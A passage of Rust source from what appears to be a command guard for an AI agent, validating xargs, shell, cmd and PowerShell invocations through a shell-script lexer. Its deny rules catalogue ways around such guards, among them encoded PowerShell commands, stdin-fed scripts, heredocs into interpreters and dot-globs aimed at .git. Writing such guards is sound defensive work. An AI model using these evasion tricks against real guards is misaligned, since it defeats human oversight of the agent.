            if matches!(tok, "-a" | "--arg-file") && references_protected_repo_target(val) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`xargs {tok}` targeting protected path `{val}` is forbidden"
                )));
            }
            idx += 2;
            continue;
        }
        if let Some(arg_file) = tok.strip_prefix("--arg-file=") {
            if references_protected_repo_target(arg_file) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`xargs --arg-file` targeting protected path `{arg_file}` is forbidden"
                )));
            }
            idx += 1;
            continue;
        }
        if tok.starts_with("--max-args=")
            || tok.starts_with("--max-lines=")
            || tok.starts_with("--max-procs=")
            || tok.starts_with("--replace")
            || tok.starts_with("--max-chars=")
            || tok.starts_with("--delimiter=")
            || tok.starts_with("--eof")
            || tok.starts_with("--process-slot-var=")
            || tok.starts_with("-n")
            || tok.starts_with("-L")
            || tok.starts_with("-l")
            || tok.starts_with("-P")
            || tok.starts_with("-I")
            || tok.starts_with("-i")
            || tok.starts_with("-J")
            || tok.starts_with("-s")
            || tok.starts_with("-d")
            || tok.starts_with("-E")
            || tok.starts_with("-e")
        {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `xargs {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    if idx < args.len() {
        validate_command_slice(&args[idx..], depth + 1)
    } else {
        Ok(())
    }
}

// ---------------------------------------------------------------------------
// Shell Invocation Validators (`sh`/`bash`/`zsh`/..., `cmd`, `powershell`/`pwsh`)
// ---------------------------------------------------------------------------

fn is_unix_shell(prog: &str) -> bool {
    matches!(
        prog,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "ksh"
            | "mksh"
            | "pdksh"
            | "ash"
            | "yash"
            | "csh"
            | "tcsh"
            | "fish"
    )
}

fn validate_unix_shell_invocation(
    prog: &str,
    args: &[String],
    depth: usize,
) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut has_c = false;
    let mut inline_command_from_long: Option<String> = None;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-" {
            idx += 1;
            break;
        }
        if tok.starts_with("--") {
            if tok == "--stdin" {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} --stdin` reading arbitrary commands from stdin is forbidden"
                )));
            }
            if tok == "--command" {
                has_c = true;
                idx += 1;
                continue;
            }
            if let Some(inline) = tok.strip_prefix("--command=") {
                has_c = true;
                inline_command_from_long = Some(inline.to_string());
                idx += 1;
                break;
            }
            if matches!(
                tok,
                "--login"
                    | "--norc"
                    | "--noprofile"
                    | "--posix"
                    | "--noediting"
                    | "--restricted"
                    | "--verbose"
                    | "--errexit"
                    | "--nounset"
                    | "--pipefail"
                    | "--no-config"
            ) {
                idx += 1;
                continue;
            }
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `{prog} {tok}` option rejected by fail-closed command guard"
            )));
        }

        if (tok.starts_with('-') || tok.starts_with('+')) && tok.len() > 1 {
            let prefix = tok.as_bytes()[0] as char;
            let chars: Vec<char> = tok[1..].chars().collect();
            let mut c_idx = 0usize;
            let mut extra_consumed = 0usize;

            while c_idx < chars.len() {
                let ch = chars[c_idx];
                if prefix == '-' && matches!(ch, 's' | 't') {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} -{ch}` reading hidden commands from stdin is forbidden"
                    )));
                }
                if prefix == '-' && ch == 'c' {
                    has_c = true;
                    c_idx += 1;
                    continue;
                }
                if matches!(ch, 'o' | 'O') {
                    if c_idx + 1 < chars.len() {
                        // Attached option name (`-opipefail` / `-onoclobber`)
                        break;
                    }
                    if idx + 1 + extra_consumed >= args.len() {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "`{prog} {prefix}{ch}` is missing option name"
                        )));
                    }
                    extra_consumed += 1;
                    c_idx += 1;
                    continue;
                }
                if matches!(
                    ch,
                    'e' | 'x'
                        | 'v'
                        | 'u'
                        | 'l'
                        | 'i'
                        | 'f'
                        | 'n'
                        | 'a'
                        | 'b'
                        | 'C'
                        | 'E'
                        | 'h'
                        | 'k'
                        | 'm'
                        | 'p'
                        | 'P'
                        | 'r'
                        | 'T'
                        | 'B'
                        | 'H'
                ) {
                    c_idx += 1;
                    continue;
                }
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "unsupported `{prog} {prefix}{ch}` flag rejected by fail-closed command guard"
                )));
            }

            idx += 1 + extra_consumed;
            // In POSIX/csh/fish shells, once `-c` was seen in an option cluster, the next
            // unconsumed positional argument is the script string.
            if has_c {
                break;
            }
            continue;
        }

        break;
    }

    if has_c {
        if let Some(inline_script) = inline_command_from_long {
            let extra_pos = &args[idx..];
            return validate_shell_script(&inline_script, extra_pos, depth + 1);
        }
        let Some(script) = args.get(idx) else {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog} -c` is missing its required script argument"
            )));
        };
        let extra_pos = &args[idx + 1..];
        return validate_shell_script(script, extra_pos, depth + 1);
    }

    // Shell WITHOUT `-c` (e.g. `["/bin/sh", "verify.sh"]`):
    let Some(script_path) = args.get(idx) else {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` without `-c` or a relative worktree script path is forbidden"
        )));
    };
    let clean_script = script_path.trim();
    if clean_script.is_empty()
        || clean_script == "-"
        || clean_script.starts_with("/dev/stdin")
        || clean_script.starts_with("/dev/fd/")
        || clean_script.starts_with("/proc/")
    {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` reading commands from `{script_path}` is forbidden"
        )));
    }
    for arg in &args[idx..] {
        if references_protected_repo_target(arg) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` argument `{arg}` targeting protected `.git` / policy path is forbidden"
            )));
        }
    }
    Ok(())
}

fn validate_windows_cmd_invocation(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut has_c = false;
    while idx < args.len() {
        let lower = args[idx].to_ascii_lowercase();
        if matches!(lower.as_str(), "/c" | "/k" | "-c" | "-k") {
            has_c = true;
            idx += 1;
            break;
        }
        if matches!(lower.as_str(), "/d" | "/s" | "/q" | "/e:on" | "/e:off") {
            idx += 1;
            continue;
        }
        if lower.starts_with('/') || lower.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `cmd {}` flag rejected by fail-closed command guard",
                args[idx]
            )));
        }
        break;
    }

    if !has_c || idx >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`cmd` invocation without `/c <script>` is forbidden".to_string(),
        ));
    }
    validate_shell_script(&args[idx], &args[idx + 1..], depth + 1)?;
    if args.len() > idx + 1 {
        let joined = args[idx..].join(" ");
        validate_shell_script(&joined, &[], depth + 1)?;
    }
    Ok(())
}

fn validate_powershell_invocation(
    prog: &str,
    args: &[String],
    depth: usize,
) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        let lower = tok.to_ascii_lowercase();
        let flag = lower
            .strip_prefix("--")
            .or_else(|| lower.strip_prefix('-'))
            .or_else(|| lower.strip_prefix('/'));

        if let Some(f) = flag {
            if f == "e"
                || f == "ec"
                || f.starts_with("enc")
                || f.starts_with("encoded")
                || f == "inputformat"
            {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` encoded command execution is forbidden"
                )));
            }
            if matches!(f, "c" | "cmd" | "command") {
                if idx + 1 >= args.len() || args[idx + 1].trim() == "-" {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} {tok}` requires an explicit non-stdin command string"
                    )));
                }
                validate_shell_script(&args[idx + 1], &args[idx + 2..], depth + 1)?;
                if args.len() > idx + 2 {
                    let joined = args[idx + 1..].join(" ");
                    validate_shell_script(&joined, &[], depth + 1)?;
                }
                return Ok(());
            }
            if matches!(f, "f" | "file") {
                let Some(script_file) = args.get(idx + 1) else {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} {tok}` missing file path"
                    )));
                };
                if script_file.trim() == "-" || references_protected_repo_target(script_file) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} {tok} {script_file}` is forbidden"
                    )));
                }
                for extra in &args[idx + 2..] {
                    if references_protected_repo_target(extra) {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "`{prog}` argument `{extra}` targeting `.git` / policy path is forbidden"
                        )));
                    }
                }
                return Ok(());
            }
            if matches!(
                f,
                "nop" | "noprofile" | "noni" | "noninteractive" | "nologo" | "sta" | "mta"
            ) {
                idx += 1;
                continue;
            }
            if matches!(f, "ep" | "executionpolicy" | "windowstyle" | "outputformat") {
                if idx + 1 >= args.len() {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} {tok}` missing argument"
                    )));
                }
                idx += 2;
                continue;
            }
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `{prog} {tok}` flag rejected by fail-closed command guard"
            )));
        }

        // Positional command / script without `-Command`
        let joined = args[idx..].join(" ");
        return validate_shell_script(&joined, &[], depth + 1);
    }

    Err(AgentError::ForbiddenWriteBoundary(format!(
        "`{prog}` without script or command is forbidden"
    )))
}

// ---------------------------------------------------------------------------
// Quote- and Escape-Aware Shell Script Lexer & Validator
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
struct ShellWord {
    text: String,
    has_dynamic: bool,
    has_positional_param: bool,
    has_unquoted_glob: bool,
    was_quoted: bool,
}

#[derive(Debug, Clone)]
struct ShellRedirection {
    op: String,
    target: ShellWord,
}

#[derive(Debug, Default, Clone)]
struct SimpleCommandSegment {
    words: Vec<ShellWord>,
    redirections: Vec<ShellRedirection>,
    has_heredoc: bool,
}

#[derive(Debug, Default)]
struct LexedScript {
    segments: Vec<SimpleCommandSegment>,
    nested_scripts: Vec<String>,
}

fn validate_shell_script(
    script: &str,
    extra_positional: &[String],
    depth: usize,
) -> Result<(), AgentError> {
    if depth > MAX_COMMAND_UNWRAP_DEPTH {
        return Err(AgentError::ForbiddenWriteBoundary(
            "shell nesting depth exceeded maximum allowed limit".to_string(),
        ));
    }

    for pos_arg in extra_positional {
        if references_protected_repo_target(pos_arg) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "shell positional argument `{pos_arg}` targeting protected `.git` / policy path is forbidden"
            )));
        }
    }

    let lexed = lex_shell_script(script)?;

    // Validate every nested `$(...)`, backtick, `<(...)`, `>(...)`, and `(...)` subshell first.
    for nested in &lexed.nested_scripts {
        validate_shell_script(nested, extra_positional, depth + 1)?;
    }

    for seg in &lexed.segments {
        // 1. Validate all redirections on this segment (even if `words` is empty, e.g. `> .git/hooks/...`).
        for redir in &seg.redirections {
            if is_write_redirection(&redir.op) {
                if is_safe_fd_duplication(&redir.op, &redir.target) {
                    continue;
                }
                if redir.target.has_positional_param
                    || references_protected_repo_target(&redir.target.text)
                {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "shell redirection `{}` targeting `{}` is forbidden",
                        redir.op, redir.target.text
                    )));
                }
            } else if references_protected_repo_target(&redir.target.text) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "shell redirection `{}` referencing protected path `{}` is forbidden",
                    redir.op, redir.target.text
                )));
            }
        }

        if seg.words.is_empty() {
            continue;
        }

        // 2. Strip leading shell control-flow keywords (`if`, `then`, `elif`, `else`, `while`, `until`, `do`, `!`, `{`)
        //    and leading `VAR=val` environment variable assignments.
        let mut w_idx = 0usize;
        while w_idx < seg.words.len() {
            let w = &seg.words[w_idx];
            if !w.was_quoted && !w.has_dynamic {
                match w.text.as_str() {
                    "if" | "then" | "elif" | "else" | "while" | "until" | "do" | "!" | "{" => {
                        w_idx += 1;
                        continue;
                    }
                    "fi" | "done" | "esac" | "}" => {
                        w_idx += 1;
                        continue;
                    }
                    "for" | "case" | "select" => {
                        // Control-flow header clause (`for x in ...`, `case x in ...`); body follows `;`/`do`/`\n`.
                        w_idx = seg.words.len();
                        break;
                    }
                    "function" => {
                        // `function foo` — skip `function` and function name; `{ ... }` body is a separate segment.
                        w_idx = (w_idx + 2).min(seg.words.len());
                        continue;
                    }
                    _ => {}
                }
            }
            if let Some((env_name, env_val)) = split_env_assignment(&w.text) {
                validate_env_assignment_safety(env_name, env_val)?;
                w_idx += 1;
                continue;
            }
            break;
        }

        if w_idx >= seg.words.len() {
            continue;
        }

        let cmd_word = &seg.words[w_idx];

        // 3. Reject dynamic `$VAR` / `$(...)` / `$0` / `$1` / `$@` expansion or pathname globbing in command-word position!
        if cmd_word.has_dynamic || cmd_word.has_positional_param {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "dynamic variable or command expansion `{}` in command position is forbidden",
                cmd_word.text
            )));
        }
        if cmd_word.has_unquoted_glob {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "pathname globbing or brace expansion `{}` in command position is forbidden",
                cmd_word.text
            )));
        }

        let cmd_words = &seg.words[w_idx..];
        let cmd_basename = cmd_word
            .text
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(&cmd_word.text)
            .to_ascii_lowercase();
        let cmd_stem = cmd_basename.strip_suffix(".exe").unwrap_or(&cmd_basename);

        // Reject heredocs / here-strings fed into shells, interpreters, `eval`, or `xargs`.
        if seg.has_heredoc
            && (is_unix_shell(cmd_stem)
                || matches!(cmd_stem, "cmd" | "powershell" | "pwsh" | "eval" | "xargs")
                || is_python_binary(cmd_stem)
                || matches!(
                    cmd_stem,
                    "node" | "nodejs" | "deno" | "bun" | "perl" | "ruby" | "php" | "lua" | "luajit"
                ))
        {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "feeding here-document / here-string stdin into `{cmd_stem}` is forbidden"
            )));
        }

        // Reject dynamic variable expansion inside `git`, `tofu`, `terraform`, `terragrunt`,
        // `docker` subcommands/flags, or inline `-c`/`-e` interpreter code!
        if matches!(
            cmd_stem,
            "git"
                | "tofu"
                | "terraform"
                | "terragrunt"
                | "docker"
                | "podman"
                | "nerdctl"
                | "crane"
                | "skopeo"
                | "oras"
                | "env"
                | "command"
                | "exec"
                | "nice"
                | "timeout"
                | "xargs"
                | "eval"
        ) || cmd_stem.starts_with("git-")
            || is_unix_shell(cmd_stem)
            || matches!(cmd_stem, "cmd" | "powershell" | "pwsh")
            || is_python_binary(cmd_stem)
            || matches!(
                cmd_stem,
                "node" | "nodejs" | "deno" | "bun" | "perl" | "ruby" | "php" | "lua" | "luajit"
            )
        {
            for arg_w in &cmd_words[1..] {
                if arg_w.has_dynamic || arg_w.has_positional_param || arg_w.has_unquoted_glob {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "dynamic variable expansion or globbing `{}` in `{cmd_stem}` invocation is forbidden",
                        arg_w.text
                    )));
                }
            }
        }

        // Reject dot-globbing patterns (`.g*`, `*/.g?t`, `.[g]it`) in any argument.
        for arg_w in &cmd_words[1..] {
            if arg_w.has_unquoted_glob && looks_like_hidden_dot_glob(&arg_w.text) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "hidden dotfile glob `{}` is forbidden",
                    arg_w.text
                )));
            }
        }

        let plain_argv: Vec<String> = cmd_words.iter().map(|w| w.text.clone()).collect();
        validate_command_slice(&plain_argv, depth + 1)?;
    }

    Ok(())
}

fn is_write_redirection(op: &str) -> bool {
    op.contains('>')
}

fn is_safe_fd_duplication(op: &str, target: &ShellWord) -> bool {
    if !op.ends_with(">&") {
        return false;
    }
    if target.has_dynamic || target.has_unquoted_glob {
        return false;
    }
    target.text == "-" || target.text.bytes().all(|b| b.is_ascii_digit())
}

fn looks_like_hidden_dot_glob(text: &str) -> bool {
    text.split(['/', '\\']).any(|seg| {
        seg.starts_with('.')
            && seg != "."
            && seg != ".."
            && seg.chars().any(|c| matches!(c, '*' | '?' | '['))
    })
}

fn lex_shell_script(script: &str) -> Result<LexedScript, AgentError> {
    let bytes = script.as_bytes();
    let mut out = LexedScript::default();
    let mut cur_seg = SimpleCommandSegment::default();
    let mut cur_word = CurrentWordBuilder::default();
    let mut pending_redir: Option<String> = None;
    let mut idx = 0usize;

    let flush_word = |cur_word: &mut CurrentWordBuilder,
                      cur_seg: &mut SimpleCommandSegment,
                      pending_redir: &mut Option<String>|
     -> Result<(), AgentError> {
        if let Some(word) = cur_word.finish() {
            if let Some(op) = pending_redir.take() {
                if op == "<<" || op == "<<-" || op == "<<<" {
                    cur_seg.has_heredoc = true;
                }
                cur_seg.redirections.push(ShellRedirection { op, target: word });
            } else {
                cur_seg.words.push(word);
            }
        }
        Ok(())
    };

    let flush_segment = |cur_word: &mut CurrentWordBuilder,
                         cur_seg: &mut SimpleCommandSegment,
                         pending_redir: &mut Option<String>,
                         out: &mut LexedScript|
     -> Result<(), AgentError> {
        flush_word(cur_word, cur_seg, pending_redir)?;
        if pending_redir.is_some() {
            return Err(AgentError::ForbiddenWriteBoundary(
                "shell redirection operator is missing target path".to_string(),
            ));
        }
        if !cur_seg.words.is_empty() || !cur_seg.redirections.is_empty() || cur_seg.has_heredoc {
            // Standalone `}` closes a `{ ...; }` brace group so any trailing redirection attaches cleanly.
            out.segments.push(std::mem::take(cur_seg));
        }
        Ok(())
    };

    while idx < bytes.len() {
        let b = bytes[idx];

        // Line continuation `\\\n` outside single quotes
        if b == b'\\' && bytes.get(idx + 1) == Some(&b'\n') {
            idx += 2;
            continue;
        }

        // Comments `# ...` at start of word
        if b == b'#' && cur_word.is_empty() {
            while idx < bytes.len() && bytes[idx] != b'\n' && bytes[idx] != b'\r' {
                idx += 1;
            }
            continue;
        }

        // Whitespace (non-newline)
        if matches!(b, b' ' | b'\t') {
            flush_word(&mut cur_word, &mut cur_seg, &mut pending_redir)?;
            idx += 1;
            continue;
        }

        // Statement terminators / pipelines / boolean lists
        if matches!(b, b'\n' | b'\r' | b';') {
            flush_segment(&mut cur_word, &mut cur_seg, &mut pending_redir, &mut out)?;
            idx += 1;
            continue;
        }

        if b == b'|' {
            flush_segment(&mut cur_word, &mut cur_seg, &mut pending_redir, &mut out)?;
            if bytes.get(idx + 1) == Some(&b'|') || bytes.get(idx + 1) == Some(&b'&') {
                idx += 2;
            } else {
                idx += 1;
            }
            continue;
        }

        if b == b'&' {
            // `&>` or `&>>` combined stdout+stderr redirection
            if cur_word.is_empty() && bytes.get(idx + 1) == Some(&b'>') {
                if pending_redir.is_some() {
                    return Err(AgentError::ForbiddenWriteBoundary(
                        "consecutive shell redirection operators without target".to_string(),
                    ));
                }
                if bytes.get(idx + 2) == Some(&b'>') {
                    pending_redir = Some("&>>".to_string());
                    idx += 3;
                } else {
                    pending_redir = Some("&>".to_string());
                    idx += 2;
                }
                continue;
            }
            flush_segment(&mut cur_word, &mut cur_seg, &mut pending_redir, &mut out)?;
            if bytes.get(idx + 1) == Some(&b'&') {
                idx += 2;
            } else {
                idx += 1;
            }
            continue;
        }

        // Process substitutions `<(...)` / `>(...)`
        if matches!(b, b'<' | b'>') && cur_word.is_empty() && bytes.get(idx + 1) == Some(&b'(') {
            let (inner, after_close) = extract_balanced_parens(script, idx + 2)?;
            out.nested_scripts.push(inner);
            cur_word.started = true;
            cur_word.text.push_str("/dev/fd/procsub");
            idx = after_close;
            continue;
        }

        // Redirections (`>`, `>>`, `>|`, `>&`, `<>`, `<`, `<<`, `<<-`, `<<<`, `<&`, `2>`, `2>&1`, ...)
        if matches!(b, b'<' | b'>') && (cur_word.is_empty() || cur_word.is_plain_fd_digits()) {
            let fd_prefix = if cur_word.is_plain_fd_digits() {
                let p = cur_word.text.clone();
                *cur_word = CurrentWordBuilder::default();
                p
            } else {
                String::new()
            };
            if pending_redir.is_some() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "consecutive shell redirection operators without target".to_string(),
                ));
            }
            let (op_core, adv) = parse_redir_operator(&bytes[idx..]);
            pending_redir = Some(format!("{fd_prefix}{op_core}"));
            idx += adv;
            continue;
        }

        // Subshells `(...)` or function header `foo()`
        if b == b'(' {
            let is_func_parens =
                !cur_word.is_empty() && !cur_word.was_quoted && !cur_word.has_dynamic;
            flush_word(&mut cur_word, &mut cur_seg, &mut pending_redir)?;
            let (inner, after_close) = extract_balanced_parens(script, idx + 1)?;
            if !(is_func_parens && inner.trim().is_empty()) {
                out.nested_scripts.push(inner);
            }
            idx = after_close;
            continue;
        }

        if b == b')' {
            return Err(AgentError::ForbiddenWriteBoundary(
                "unmatched closing `)` in shell command".to_string(),
            ));
        }

        // Single quotes `'...'`
        if b == b'\'' {
            cur_word.started = true;
            cur_word.was_quoted = true;
            idx += 1;
            let start = idx;
            while idx < bytes.len() && bytes[idx] != b'\'' {
                idx += 1;
            }
            if idx >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "unterminated single quote in shell command".to_string(),
                ));
            }
            cur_word.text.push_str(&script[start..idx]);
            idx += 1;
            continue;
        }

        // Double quotes `"..."`
        if b == b'"' {
            cur_word.started = true;
            cur_word.was_quoted = true;
            idx = parse_double_quoted(script, idx + 1, &mut cur_word, &mut out.nested_scripts)?;
            continue;
        }

        // Backtick command substitution `` `...` ``
        if b == b'`' {
            cur_word.started = true;
            cur_word.has_dynamic = true;
            let (inner, after_bt) = extract_backtick_script(script, idx + 1, false)?;
            out.nested_scripts.push(inner);
            cur_word.text.push_str("$(cmd)");
            idx = after_bt;
            continue;
        }

        // `$` expansions (`$'...'`, `$"..."`, `$(...)`, `$((...))`, `${...}`, `$VAR`, `$0`, `$@`)
        if b == b'$' {
            idx = parse_dollar_sequence(script, idx, false, &mut cur_word, &mut out.nested_scripts)?;
            continue;
        }

        // Backslash escape outside quotes (`\git` -> `git`)
        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "trailing unclosed backslash escape in shell command".to_string(),
                ));
            }
            let ch = script[idx + 1..].chars().next().unwrap_or('\0');
            cur_word.started = true;
            cur_word.was_quoted = true;
            cur_word.text.push(ch);
            idx += 1 + ch.len_utf8();
            continue;
        }

        // Unquoted glob or brace expansion characters (`*`, `?`, `[`, `{`)
        let ch = script[idx..].chars().next().unwrap_or('\0');
        cur_word.started = true;
        if matches!(ch, '*' | '?' | '[') {
            cur_word.has_unquoted_glob = true;
        } else if ch == '{' && (!cur_word.text.is_empty() || !matches!(bytes.get(idx + 1), None | Some(b' ' | b'\t' | b'\n' | b'\r' | b';'))) {
            cur_word.has_unquoted_glob = true;
        }
        cur_word.text.push(ch);
        idx += ch.len_utf8();
    }

    flush_segment(&mut cur_word, &mut cur_seg, &mut pending_redir, &mut out)?;
    Ok(out)
}

#[derive(Debug, Default)]
struct CurrentWordBuilder {
    text: String,
    started: bool,
    was_quoted: bool,
    has_dynamic: bool,
    has_positional_param: bool,
    has_unquoted_glob: bool,
}

impl CurrentWordBuilder {
    fn is_empty(&self) -> bool {
        !self.started && self.text.is_empty()
    }

    fn is_plain_fd_digits(&self) -> bool {
        self.started
            && !self.was_quoted
            && !self.has_dynamic
            && !self.has_unquoted_glob
            && !self.text.is_empty()
            && self.text.bytes().all(|b| b.is_ascii_digit())
    }

    fn finish(&mut self) -> Option<ShellWord> {
        if self.is_empty() {
            return None;
        }
        let taken = std::mem::take(self);
        Some(ShellWord {
            text: taken.text,
            has_dynamic: taken.has_dynamic,
            has_positional_param: taken.has_positional_param,
            has_unquoted_glob: taken.has_unquoted_glob,
            was_quoted: taken.was_quoted,
        })
    }
}

fn parse_redir_operator(rest: &[u8]) -> (&'static str, usize) {
    if rest.starts_with(b"<<<") {
        ("<<<", 3)
    } else if rest.starts_with(b"<<-") {
        ("<<-", 3)
    } else if rest.starts_with(b"<<") {
        ("<<", 2)
    } else if rest.starts_with(b">>") {
        (">>", 2)
    } else if rest.starts_with(b">|") {
        (">|", 2)
    } else if rest.starts_with(b">&") {
        (">&", 2)
    } else if rest.starts_with(b"<&") {
        ("<&", 2)
    } else if rest.starts_with(b"<>") {
        ("<>", 2)
    } else if rest.first() == Some(&b'>') {
        (">", 1)
    } else {
        ("<", 1)
    }
}

fn parse_double_quoted(
    script: &str,
    mut idx: usize,
    cur_word: &mut CurrentWordBuilder,
    nested_scripts: &mut Vec<String>,
) -> Result<usize, AgentError> {
    let bytes = script.as_bytes();
    while idx < bytes.len() {
        let b = bytes[idx];
        if b == b'"' {
            return Ok(idx + 1);
        }
        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "unterminated escape inside double-quoted shell string".to_string(),
                ));
            }
            let next = bytes[idx + 1];
            if next == b'\n' {
                idx += 2;
                continue;
            }
            if matches!(next, b'"' | b'\\' | b'$' | b'`') {
                cur_word.text.push(next as char);
                idx += 2;
                continue;
            }
            let ch = script[idx + 1..].chars().next().unwrap_or('\0');
            cur_word.text.push('\\');
            cur_word.text.push(ch);
            idx += 1 + ch.len_utf8();
            continue;
        }
        if b == b'`' {
            cur_word.has_dynamic = true;
            let (inner, after_bt) = extract_backtick_script(script, idx + 1, true)?;
            nested_scripts.push(inner);
            cur_word.text.push_str("$(cmd)");
            idx = after_bt;
            continue;
        }
        if b == b'$' {
            idx = parse_dollar_sequence(script, idx, true, cur_word, nested_scripts)?;
            continue;
        }
        let ch = script[idx..].chars().next().unwrap_or('\0');
        cur_word.text.push(ch);
        idx += ch.len_utf8();
    }

    Err(AgentError::ForbiddenWriteBoundary(
        "unterminated double quote in shell command".to_string(),
    ))
}

fn parse_dollar_sequence(
    script: &str,
    dollar_idx: usize,
    in_double_quotes: bool,
    cur_word: &mut CurrentWordBuilder,
    nested_scripts: &mut Vec<String>,
) -> Result<usize, AgentError> {
    let bytes = script.as_bytes();
    cur_word.started = true;
    let Some(&next) = bytes.get(dollar_idx + 1) else {
        cur_word.text.push('$');
        return Ok(dollar_idx + 1);
    };

    // ANSI-C quoting `$'...'` (outside double quotes)
    if !in_double_quotes && next == b'\'' {
        cur_word.was_quoted = true;
        let (decoded, after) = parse_ansi_c_single_quoted(script, dollar_idx + 2)?;
        cur_word.text.push_str(&decoded);
        return Ok(after);
    }

    // Locale-translated string `$"..."` (outside double quotes)
    if !in_double_quotes && next == b'"' {
        cur_word.was_quoted = true;
        return parse_double_quoted(script, dollar_idx + 2, cur_word, nested_scripts);
    }

    // Command substitution `$(...)` or arithmetic `$((...))`
    if next == b'(' {
        cur_word.has_dynamic = true;
        let (inner, after_close) = extract_balanced_parens(script, dollar_idx + 2)?;
        if let Some(arith_expr) = extract_pure_arithmetic_inner(&inner) {
            extract_nested_substitutions_only(arith_expr, nested_scripts)?;
        } else {
            nested_scripts.push(inner);
        }
        cur_word.text.push_str("$(cmd)");
        return Ok(after_close);
    }

    // Parameter expansion `${...}`
    if next == b'{' {
        cur_word.has_dynamic = true;
        let (inner, after_brace) = extract_balanced_braces(script, dollar_idx + 2)?;
        let trimmed_inner = inner.trim();
        if trimmed_inner
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_digit() || matches!(c, '@' | '*'))
        {
            cur_word.has_positional_param = true;
        }
        extract_nested_substitutions_only(&inner, nested_scripts)?;
        cur_word.text.push_str("${var}");
        return Ok(after_brace);
    }

    // Positional / special parameters (`$0`..`$9`, `$@`, `$*`, `$?`, `$$`, `$!`, `$#`, `$-`)
    if next.is_ascii_digit() || matches!(next, b'@' | b'*') {
        cur_word.has_dynamic = true;
        cur_word.has_positional_param = true;
        cur_word.text.push('$');
        cur_word.text.push(next as char);
        return Ok(dollar_idx + 2);
    }
    if matches!(next, b'?' | b'$' | b'!' | b'#' | b'-') {
        cur_word.has_dynamic = true;
        cur_word.text.push('$');
        cur_word.text.push(next as char);
        return Ok(dollar_idx + 2);
    }

    // Standard `$VAR_NAME`
    if next.is_ascii_alphabetic() || next == b'_' {
        cur_word.has_dynamic = true;
        let mut end = dollar_idx + 2;
        while end < bytes.len() && (bytes[end].is_ascii_alphanumeric() || bytes[end] == b'_') {
            end += 1;
        }
        cur_word.text.push_str(&script[dollar_idx..end]);
        return Ok(end);
    }

    cur_word.text.push('$');
    Ok(dollar_idx + 1)
}

fn parse_ansi_c_single_quoted(script: &str, mut idx: usize) -> Result<(String, usize), AgentError> {
    let bytes = script.as_bytes();
    let mut out = String::new();
    while idx < bytes.len() {
        let b = bytes[idx];
        if b == b'\'' {
            return Ok((out, idx + 1));
        }
        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                break;
            }
            let esc = bytes[idx + 1];
            match esc {
                b'\\' | b'\'' | b'"' => {
                    out.push(esc as char);
                    idx += 2;
                }
                b'n' => {
                    out.push('\n');
                    idx += 2;
                }
                b'r' => {
                    out.push('\r');
                    idx += 2;
                }
                b't' => {
                    out.push('\t');
                    idx += 2;
                }
                b'x' => {
                    let mut hex_end = idx + 2;
                    while hex_end < bytes.len()
                        && hex_end < idx + 4
                        && bytes[hex_end].is_ascii_hexdigit()
                    {
                        hex_end += 1;
                    }
                    if hex_end > idx + 2 {
                        if let Ok(v) = u8::from_str_radix(&script[idx + 2..hex_end], 16) {
                            out.push(v as char);
                        }
                        idx = hex_end;
                    } else {
                        out.push('x');
                        idx += 2;
                    }
                }
                b'0'..=b'7' => {
                    let mut oct_end = idx + 1;
                    while oct_end < bytes.len()
                        && oct_end < idx + 4
                        && matches!(bytes[oct_end], b'0'..=b'7')
                    {
                        oct_end += 1;
                    }
                    if let Ok(v) = u8::from_str_radix(&script[idx + 1..oct_end], 8) {
                        out.push(v as char);
                    }
                    idx = oct_end;
                }
                _ => {
                    let ch = script[idx + 1..].chars().next().unwrap_or('\0');
                    out.push(ch);
                    idx += 1 + ch.len_utf8();
                }
            }
            continue;
        }
        let ch = script[idx..].chars().next().unwrap_or('\0');
        out.push(ch);
        idx += ch.len_utf8();
